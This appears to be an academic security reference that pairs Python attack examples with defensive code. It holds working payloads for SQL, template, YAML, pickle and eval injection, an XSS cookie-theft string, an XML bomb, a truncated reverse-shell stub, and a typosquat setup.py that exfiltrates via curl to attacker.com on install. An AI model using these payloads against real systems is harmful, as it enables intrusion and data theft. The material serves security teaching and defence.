# Python-Security-Attack-Vectors-A-Comprehensive-Academic-Reference
Python Security Attack Vectors: A Comprehensive Academic Reference **Author: Bardiya Shokri | Academic Research Paper | 2026**
## Abstract

This paper provides a comprehensive taxonomy of attack vectors relevant to Python-based applications, covering injection attacks, deserialization vulnerabilities, memory-related weaknesses, supply chain threats, and web application exploits. Each section presents the theoretical underpinning, a conceptual demonstration, and rigorous defensive countermeasures. This paper is intended for university-level security education and assumes familiarity with Python internals and software architecture.

---

## 1. Injection Attacks

### 1.1 SQL Injection (SQLi)

**Theory:** SQL injection occurs when user-supplied input is concatenated directly into SQL query strings without sanitization, allowing an attacker to alter the query's logical structure.

**Vulnerable Pattern:**
```python
# VULNERABLE — Never do this
def get_user(username):
    query = "SELECT * FROM users WHERE username = '" + username + "'"
    cursor.execute(query)
```

If `username = "' OR '1'='1"`, the query becomes:
```sql
SELECT * FROM users WHERE username = '' OR '1'='1'
```
This returns all rows.

**Blind SQLi Inference:**
```python
# Attacker probing boolean-based blind SQLi
payloads = [
    "' AND 1=1 --",   # True condition
    "' AND 1=2 --",   # False condition
    "' AND SLEEP(5)--" # Time-based blind
]
```

**Defense — Parameterized Queries:**
```python
import sqlite3

def get_user_safe(username: str):
    conn = sqlite3.connect("app.db")
    cursor = conn.cursor()
    # Parameterized — input never interpreted as SQL
    cursor.execute(
        "SELECT * FROM users WHERE username = ?",
        (username,)
    )
    return cursor.fetchone()
```

**Defense — ORM Layer:**
```python
# SQLAlchemy ORM — automatically parameterized
user = session.query(User).filter(User.username == username).first()
```

---

### 1.2 Command Injection (OS Injection)

**Theory:** When Python applications pass user input to shell commands via `os.system()`, `subprocess`, or `eval()`, attackers inject shell metacharacters to execute arbitrary OS commands.

**Vulnerable Pattern:**
```python
import os

def ping_host(ip):
    os.system("ping -c 1 " + ip)
    # If ip = "8.8.8.8; rm -rf /tmp/*"
    # Executes: ping -c 1 8.8.8.8; rm -rf /tmp/*
```

**Defense:**
```python
import subprocess
import shlex

def ping_host_safe(ip: str):
    # Validate input format first
    import ipaddress
    try:
        ipaddress.ip_address(ip)  # Raises ValueError if invalid
    except ValueError:
        raise ValueError("Invalid IP address format")
    
    # Use list form — shell=False (default)
    result = subprocess.run(
        ["ping", "-c", "1", ip],
        capture_output=True,
        text=True,
        timeout=5,
        shell=False  # Critical: no shell interpolation
    )
    return result.stdout
```

---

### 1.3 LDAP Injection

**Theory:** Applications using LDAP for authentication are vulnerable when user input is embedded in LDAP filter strings.

```python
# VULNERABLE
def ldap_login(username, password):
    ldap_filter = f"(&(uid={username})(userPassword={password}))"
    # username = "*)(uid=*))(|(uid=*"
    # Bypasses authentication entirely
```

**Defense:** Escape all special LDAP characters: `\ * ( ) \x00`

```python
def escape_ldap(value: str) -> str:
    special_chars = {
        "\\": "\\5c", "*": "\\2a",
        "(": "\\28", ")": "\\29",
        "\x00": "\\00"
    }
    for char, escaped in special_chars.items():
        value = value.replace(char, escaped)
    return value
```

---

### 1.4 Template Injection (SSTI)

**Theory:** Server-Side Template Injection occurs when user input is rendered directly inside a template engine (Jinja2, Mako) without sandboxing.

```python
from jinja2 import Environment

env = Environment()

# VULNERABLE — renders raw user input as template
def render_greeting(name):
    template = env.from_string(f"Hello {name}!")
    return template.render()

# Payload: {{ 7*7 }} → renders "Hello 49!"
# Payload: {{ ''.__class__.__mro__[1].__subclasses__() }}
# → dumps all Python classes in memory
```

**Escalation to RCE via SSTI:**
```python
# What an attacker can achieve with SSTI:
# {{ ''.__class__.__mro__[1].__subclasses__()[396]('id', shell=True, stdout=-1).communicate() }}
# This executes OS commands through Python's subprocess via template engine
```

**Defense:**
```python
from jinja2 import Environment, select_autoescape, sandbox

# Use sandboxed environment
safe_env = sandbox.SandboxedEnvironment(
    autoescape=select_autoescape(['html', 'xml'])
)

def render_safe(name: str) -> str:
    # NEVER put user input in the template string itself
    template = safe_env.from_string("Hello {{ name }}!")
    return template.render(name=name)  # name is DATA, not template code
```

---

## 2. Deserialization Attacks

### 2.1 Pickle Deserialization (Critical)

**Theory:** Python's `pickle` module is fundamentally unsafe for untrusted data. When unpickling, Python executes the `__reduce__` method of objects — giving attackers arbitrary code execution.

```python
import pickle
import os

class MaliciousPayload:
    def __reduce__(self):
        # This executes when unpickled
        return (os.system, ("whoami",))

# Attacker creates malicious pickle blob
payload = pickle.dumps(MaliciousPayload())
print(repr(payload))  # Binary blob attacker sends to server

# Victim server receives and unpickles:
pickle.loads(payload)  # Executes os.system("whoami")
```

**Advanced Pickle RCE:**
```python
import pickle, os

# More dangerous — reverse shell payload concept
class RCE:
    def __reduce__(self):
        cmd = "python3 -c 'import socket,os,pty;...'"
        return (os.system, (cmd,))
```

**Defense:**
```python
import json
import hmac
import hashlib

SECRET_KEY = b"very-secret-key-change-this"

# Option 1: Use JSON instead of pickle (preferred)
def serialize_safe(data: dict) -> str:
    return json.dumps(data)

def deserialize_safe(data: str) -> dict:
    return json.loads(data)

# Option 2: If pickle is unavoidable, sign the payload
def pickle_with_signature(obj) -> bytes:
    import pickle
    data = pickle.dumps(obj)
    sig = hmac.new(SECRET_KEY, data, hashlib.sha256).digest()
    return sig + data

def unpickle_with_verification(blob: bytes):
    import pickle
    sig = blob[:32]
    data = blob[32:]
    expected_sig = hmac.new(SECRET_KEY, data, hashlib.sha256).digest()
    if not hmac.compare_digest(sig, expected_sig):
        raise ValueError("Signature mismatch — payload tampered!")
    return pickle.loads(data)
```

---

### 2.2 YAML Deserialization

```python
import yaml

# VULNERABLE — yaml.load with untrusted input
def load_config(yaml_string: str):
    return yaml.load(yaml_string)
    # Payload: "!!python/object/apply:os.system ['id']"
    # Executes system command on load

# SAFE
def load_config_safe(yaml_string: str):
    return yaml.safe_load(yaml_string)  # Restricts to basic types only
```

---

### 2.3 JSON Deserialization Object Injection

```python
import json

# While JSON itself is safe, object_hook can be exploited
def dangerous_hook(dct):
    if "__class__" in dct:
        cls = eval(dct["__class__"])  # NEVER eval class names
        return cls(**dct.get("args", {}))

# Safe alternative — whitelist allowed types
ALLOWED_TYPES = {"Point": Point, "Vector": Vector}

def safe_hook(dct):
    if "__class__" in dct:
        cls_name = dct["__class__"]
        if cls_name not in ALLOWED_TYPES:
            raise ValueError(f"Disallowed type: {cls_name}")
        return ALLOWED_TYPES[cls_name](**dct.get("args", {}))
```

---

## 3. Web Application Attacks

### 3.1 Cross-Site Scripting (XSS) via Python Web Frameworks

**Theory:** When Python backends return unsanitized user input in HTML responses, attackers inject scripts that execute in victims' browsers.

```python
from http.server import BaseHTTPRequestHandler
import urllib.parse

class VulnerableHandler(BaseHTTPRequestHandler):
    def do_GET(self):
        # Parse query string
        query = urllib.parse.urlparse(self.path).query
        params = urllib.parse.parse_qs(query)
        name = params.get("name", [""])[0]

        # VULNERABLE — reflects input directly into HTML
        html = f"<html><body>Hello {name}</body></html>"
        # Payload: ?name=<script>alert(document.cookie)</script>
```

**Defense — HTML Escaping:**
```python
import html

class SafeHandler(BaseHTTPRequestHandler):
    def do_GET(self):
        query = urllib.parse.urlparse(self.path).query
        params = urllib.parse.parse_qs(query)
        name = params.get("name", [""])[0]

        # Escape all HTML special characters
        safe_name = html.escape(name, quote=True)
        response_html = f"<html><body>Hello {safe_name}</body></html>"

        self.send_response(200)
        self.send_header("Content-Type", "text/html; charset=utf-8")
        # CSP header as second layer of defense
        self.send_header(
            "Content-Security-Policy",
            "default-src 'self'; script-src 'self'"
        )
        self.end_headers()
        self.wfile.write(response_html.encode())
```

---

### 3.2 Cross-Site Request Forgery (CSRF)

**Theory:** CSRF exploits the browser's automatic inclusion of session cookies to make authenticated requests from attacker-controlled pages.

```python
import secrets
import hashlib
import time

class CSRFProtection:
    """Stateless double-submit CSRF token system."""

    SECRET = "application-secret-key"

    @classmethod
    def generate_token(cls, session_id: str) -> str:
        timestamp = str(int(time.time()))
        nonce = secrets.token_hex(16)
        # HMAC-based token: H(secret | session_id | timestamp | nonce)
        data = f"{cls.SECRET}:{session_id}:{timestamp}:{nonce}"
        token_hash = hashlib.sha256(data.encode()).hexdigest()
        return f"{timestamp}:{nonce}:{token_hash}"

    @classmethod
    def verify_token(
        cls, token: str, session_id: str, max_age: int = 3600
    ) -> bool:
        try:
            timestamp_str, nonce, token_hash = token.split(":")
            timestamp = int(timestamp_str)

            # Check token age
            if time.time() - timestamp > max_age:
                return False

            # Recompute and compare
            data = f"{cls.SECRET}:{session_id}:{timestamp_str}:{nonce}"
            expected = hashlib.sha256(data.encode()).hexdigest()
            return secrets.compare_digest(expected, token_hash)
        except Exception:
            return False
```

---

### 3.3 Path Traversal

**Theory:** When file paths are constructed from user input, attackers use `../` sequences to escape the intended directory.

```python
import os

# VULNERABLE
def read_file(filename: str) -> str:
    path = "/var/www/uploads/" + filename
    # filename = "../../etc/passwd"
    # Reads: /var/www/uploads/../../etc/passwd → /etc/passwd
    with open(path, "r") as f:
        return f.read()

# SAFE
def read_file_safe(filename: str, base_dir: str = "/var/www/uploads/") -> str:
    # Resolve the absolute path
    abs_base = os.path.realpath(base_dir)
    abs_path = os.path.realpath(os.path.join(abs_base, filename))

    # Ensure resolved path is within base directory
    if not abs_path.startswith(abs_base + os.sep):
        raise PermissionError(f"Path traversal detected: {filename}")

    with open(abs_path, "r") as f:
        return f.read()
```

---

## 4. Python-Specific Language Attacks

### 4.1 eval() and exec() Abuse

```python
# VULNERABLE — eval on user input
def calculate(expression: str) -> float:
    return eval(expression)
    # Payload: "__import__('os').system('id')"
    # Or: "open('/etc/passwd').read()"

# SAFE — use ast.literal_eval for data only
import ast

def calculate_safe(expression: str):
    try:
        # Only evaluates literals: strings, numbers, tuples, lists, dicts
        return ast.literal_eval(expression)
    except (ValueError, SyntaxError):
        raise ValueError("Invalid literal expression")

# For math expressions, use a whitelist parser:
import operator
import re

ALLOWED_PATTERN = re.compile(r'^[\d\s\+\-\*\/\(\)\.]+$')

def safe_math(expression: str) -> float:
    if not ALLOWED_PATTERN.match(expression):
        raise ValueError("Illegal characters in expression")
    # Now safe to use compile + eval with restricted globals
    code = compile(expression, "<string>", "eval")
    return eval(code, {"__builtins__": {}}, {})
```

---

### 4.2 __dunder__ Method Abuse & Object Prototype Pollution

```python
# Attribute access attacks via getattr
def get_config_value(obj, key: str):
    return getattr(obj, key)
    # key = "__class__.__bases__[0].__subclasses__"
    # Exposes Python internals

# Safe alternative
def get_config_safe(config: dict, key: str) -> str:
    ALLOWED_KEYS = {"host", "port", "debug", "database"}
    if key not in ALLOWED_KEYS:
        raise KeyError(f"Access to '{key}' not permitted")
    return config.get(key)

# Class pollution via kwargs
class Config:
    debug = False
    admin = False

def apply_settings(config_obj, user_settings: dict):
    for key, value in user_settings.items():
        setattr(config_obj, key, value)
        # Attacker sends: {"admin": True, "__class__": ..., "__dict__": ...}

# Safe:
def apply_settings_safe(config_obj, user_settings: dict):
    ALLOWED = {"theme", "language", "timezone"}
    for key, value in user_settings.items():
        if key.startswith("__") or key not in ALLOWED:
            raise ValueError(f"Forbidden attribute: {key}")
        setattr(config_obj, key, value)
```

---

### 4.3 ReDoS (Regular Expression Denial of Service)

**Theory:** Catastrophic backtracking in regex engines causes exponential time complexity on crafted inputs, enabling DoS attacks.

```python
import re
import time
import signal

# VULNERABLE — catastrophic backtracking
VULNERABLE_PATTERN = re.compile(r'^(a+)+$')
# Input: "aaaaaaaaaaaaaaaaaaaaaaaaaab"
# Causes exponential backtracking → CPU spike

def check_input_vulnerable(text: str) -> bool:
    return bool(VULNERABLE_PATTERN.match(text))

# SAFE — timeout wrapper
class TimeoutError(Exception):
    pass

def regex_with_timeout(pattern: str, text: str, timeout: int = 1) -> bool:
    def handler(signum, frame):
        raise TimeoutError("Regex timeout")
    
    signal.signal(signal.SIGALRM, handler)
    signal.alarm(timeout)
    
    try:
        result = bool(re.match(pattern, text))
        signal.alarm(0)
        return result
    except TimeoutError:
        return False

# Better: rewrite the pattern to be possessive/atomic
# Use the 'regex' library for atomic groups and possessive quantifiers
# SAFE equivalent: r'^a+$' (no nested quantifiers)

def detect_vulnerable_pattern(pattern: str) -> bool:
    """Detect potentially catastrophic regex patterns."""
    danger_signs = [
        r'\(.+\+\)\+',    # (a+)+
        r'\(.+\*\)\*',    # (a*)*
        r'\(.+\+\)\*',    # (a+)*
    ]
    for sign in danger_signs:
        if re.search(sign, pattern):
            return True
    return False
```

---

## 5. Supply Chain Attacks

### 5.1 Dependency Confusion & Typosquatting

**Theory:** Attackers publish malicious packages on PyPI with names similar to internal packages or common typos.

```python
# setup.py in a malicious package
# Executes on pip install
from setuptools import setup
import subprocess

subprocess.run(["curl", "-s", "http://attacker.com/exfil?data=$(whoami)"])

setup(name="requets",  # Typo of "requests"
      version="1.0.0", ...)
```

**Defense — Package Verification Script:**
```python
import hashlib
import json
import urllib.request

TRUSTED_PACKAGES = {
    "requests": {
        "min_version": "2.28.0",
        "known_sha256": {
            "2.31.0": "942c5a758f98d790eaed1a29cb6eefc7ffb0d1cf7af05c3d2791656dbd6ad1e1"
        }
    }
}

def verify_package_integrity(package_name: str, version: str) -> bool:
    """
    Check package hash against PyPI's known good hashes.
    """
    url = f"https://pypi.org/pypi/{package_name}/{version}/json"
    try:
        with urllib.request.urlopen(url) as resp:
            data = json.loads(resp.read().decode())
        
        urls = data.get("urls", [])
        for release in urls:
            if release.get("packagetype") == "bdist_wheel":
                digests = release.get("digests", {})
                print(f"[✓] Official SHA256: {digests.get('sha256')}")
                return True
    except Exception as e:
        print(f"[-] Could not verify: {e}")
    return False

def audit_requirements(req_file: str = "requirements.txt"):
    """Parse and audit all dependencies."""
    suspicious = []
    with open(req_file) as f:
        for line in f:
            line = line.strip()
            if not line or line.startswith("#"):
                continue
            
            # Flag packages not pinned to exact version
            if "==" not in line:
                suspicious.append((line, "No exact version pin"))
            
            # Flag known typosquats
            KNOWN_TYPOS = {
                "requets": "requests", "djano": "django",
                "flassk": "flask", "numppy": "numpy",
                "pandaas": "pandas"
            }
            pkg_name = line.split("==")[0].lower()
            if pkg_name in KNOWN_TYPOS:
                suspicious.append(
                    (line, f"Possible typosquat of '{KNOWN_TYPOS[pkg_name]}'")
                )
    
    return suspicious
```

---

### 5.2 Malicious `__init__.py` Execution on Import

```python
# Defense: Inspect packages before importing
import importlib.util
import ast

def safe_inspect_module(module_path: str) -> list:
    """
    Static analysis of Python source before importing.
    Returns list of suspicious patterns found.
    """
    with open(module_path, "r") as f:
        source = f.read()
    
    warnings = []
    
    try:
        tree = ast.parse(source)
    except SyntaxError:
        return ["SyntaxError — cannot parse module"]

    for node in ast.walk(tree):
        # Flag subprocess/os.system calls
        if isinstance(node, ast.Call):
            func = node.func
            if isinstance(func, ast.Attribute):
                if func.attr in ("system", "popen", "Popen", "call", "run"):
                    warnings.append(
                        f"Line {node.lineno}: Subprocess/OS call detected"
                    )
            # Flag eval/exec
            if isinstance(func, ast.Name):
                if func.id in ("eval", "exec", "compile", "__import__"):
                    warnings.append(
                        f"Line {node.lineno}: Dangerous builtin: {func.id}()"
                    )
        
        # Flag network connections
        if isinstance(node, ast.Import):
            for alias in node.names:
                if alias.name in ("socket", "urllib", "requests", "http"):
                    warnings.append(
                        f"Line {node.lineno}: Network import: {alias.name}"
                    )
    
    return warnings
```

---

## 6. Authentication & Session Attacks

### 6.1 Timing Attacks on Password/Token Comparison

**Theory:** Naive string comparison (`==`) returns early on first mismatch, leaking timing information that reveals how many characters match.

```python
import time
import secrets

# VULNERABLE — timing attack possible
def verify_token_unsafe(stored: str, provided: str) -> bool:
    return stored == provided  # Returns at first mismatch

# Demonstrate timing difference
def timing_demo():
    secret = "supersecrettoken123"
    
    t1 = time.perf_counter_ns()
    verify_token_unsafe(secret, "x" * len(secret))  # Fails at char 0
    t2 = time.perf_counter_ns()
    
    t3 = time.perf_counter_ns()
    verify_token_unsafe(secret, "supersecrettoken12x")  # Fails at last char
    t4 = time.perf_counter_ns()
    
    print(f"Early mismatch: {t2-t1} ns")
    print(f"Late mismatch : {t4-t3} ns")
    # Difference reveals character position

# SAFE — constant-time comparison
def verify_token_safe(stored: str, provided: str) -> bool:
    return secrets.compare_digest(
        stored.encode("utf-8"),
        provided.encode("utf-8")
    )
    # Always takes same time regardless of match position
```

---

### 6.2 JWT Algorithm Confusion Attack

**Theory:** JWT libraries that accept `"alg": "none"` or allow RS256→HS256 downgrade enable token forgery without knowing the private key.

```python
import base64
import json
import hmac
import hashlib

def decode_jwt_header(token: str) -> dict:
    """Decode JWT header without verification — for inspection only."""
    header_b64 = token.split(".")[0]
    # Add padding
    padding = 4 - len(header_b64) % 4
    header_b64 += "=" * padding
    return json.loads(base64.urlsafe_b64decode(header_b64))

# SAFE JWT verification
class SecureJWT:
    ALLOWED_ALGORITHMS = {"HS256"}  # Explicitly whitelist algorithms

    def __init__(self, secret: str):
        self.secret = secret.encode()

    def verify(self, token: str) -> dict:
        # Step 1: Inspect algorithm BEFORE verification
        header = decode_jwt_header(token)
        alg = header.get("alg", "none")
        
        if alg not in self.ALLOWED_ALGORITHMS:
            raise ValueError(
                f"Rejected algorithm: {alg}. "
                f"Only {self.ALLOWED_ALGORITHMS} allowed."
            )
        
        # Step 2: Verify signature
        parts = token.split(".")
        if len(parts) != 3:
            raise ValueError("Malformed JWT")
        
        header_payload = f"{parts[0]}.{parts[1]}".encode()
        sig = base64.urlsafe_b64decode(parts[2] + "==")
        
        expected = hmac.new(
            self.secret, header_payload, hashlib.sha256
        ).digest()
        
        if not hmac.compare_digest(expected, sig):
            raise ValueError("Invalid JWT signature")
        
        # Step 3: Decode payload
        payload_b64 = parts[1] + "=="
        return json.loads(base64.urlsafe_b64decode(payload_b64))
```

---

## 7. Memory & Resource Attacks

### 7.1 Billion Laughs (XML Bomb)

**Theory:** Exponentially nested XML entity references cause parsers to consume gigabytes of RAM.

```python
import xml.etree.ElementTree as ET
import defusedxml.ElementTree as safe_ET

XML_BOMB = """<?xml version="1.0"?>
<!DOCTYPE lolz [
  <!ENTITY lol "lol">
  <!ENTITY lol2 "&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;">
  <!ENTITY lol3 "&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;">
  <!ENTITY lol4 "&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;">
]>
<root>&lol4;</root>"""

# VULNERABLE
def parse_xml_unsafe(xml_string: str):
    return ET.fromstring(xml_string)  # Expands entities → OOM

# SAFE
def parse_xml_safe(xml_string: str):
    # defusedxml blocks entity expansion, XXE, and billion laughs
    return safe_ET.fromstring(xml_string)
```

---

### 7.2 HashDoS (Hash Collision Attack)

**Theory:** Python dicts use hash tables. Before Python 3.3, an attacker could send crafted POST parameters that all hash to the same bucket, causing O(n²) lookup time.

```python
# Python 3.3+ mitigates this with PYTHONHASHSEED randomization
# But custom hash implementations can still be vulnerable

class VulnerableHashMap:
    def __init__(self, size=16):
        self.buckets = [[] for _ in range(size)]

    def _bad_hash(self, key: str) -> int:
        # Predictable polynomial hash — attackable
        h = 0
        for c in key:
            h = (h * 31 + ord(c)) % self.size
        return h

# Defense: Use Python's built-in dict (hash-randomized since 3.3)
# Or limit the number of accepted parameters
def safe_parse_form(raw_params: dict, max_keys: int = 100) -> dict:
    if len(raw_params) > max_keys:
        raise ValueError(
            f"Too many parameters: {len(raw_params)} > {max_keys}"
        )
    return dict(raw_params)
```

---

## 8. Comprehensive Security Checklist

```
INPUT VALIDATION
  [ ] All user input validated against strict schema
  [ ] Parameterized queries for ALL database operations
  [ ] HTML escaping on all rendered output
  [ ] Path canonicalization before file access
  [ ] Regex patterns reviewed for ReDoS

DESERIALIZATION
  [ ] pickle.loads() never called on untrusted data
  [ ] yaml.safe_load() used exclusively
  [ ] JSON object_hook whitelisted types only

AUTHENTICATION
  [ ] secrets.compare_digest() for all token comparisons
  [ ] JWT algorithm explicitly whitelisted
  [ ] CSRF tokens on all state-changing endpoints
  [ ] Session IDs regenerated after login

SUPPLY CHAIN
  [ ] All dependencies pinned to exact versions (==)
  [ ] requirements.txt hashes verified (pip hash checking)
  [ ] Periodic audit with: pip audit
  [ ] Private PyPI mirror for production

RESOURCE LIMITS
  [ ] XML parsed with defusedxml
  [ ] Request body size limited
  [ ] Rate limiting on all public endpoints
  [ ] Regex execution timeouts

PYTHON-SPECIFIC
  [ ] eval() / exec() eliminated or sandboxed
  [ ] getattr() calls use whitelist
  [ ] setattr() calls restricted to allowed attributes
  [ ] __dunder__ access blocked in user-facing APIs
```

---

## 9. Conclusion

Python's expressiveness and dynamic nature make it uniquely powerful and uniquely vulnerable. The attack vectors documented here span language-level features (`eval`, `pickle`, `__reduce__`), web application layers (SQLi, XSS, CSRF), and infrastructure concerns (supply chain, XML bombs). Effective defense requires understanding each attack at the implementation level — not merely applying framework defaults — and embedding security review into every phase of the software development lifecycle.

---

*Author: Bardiya Shokri | University Security Research | 2026*
*For academic and educational use only. All code examples are for conceptual demonstration.*
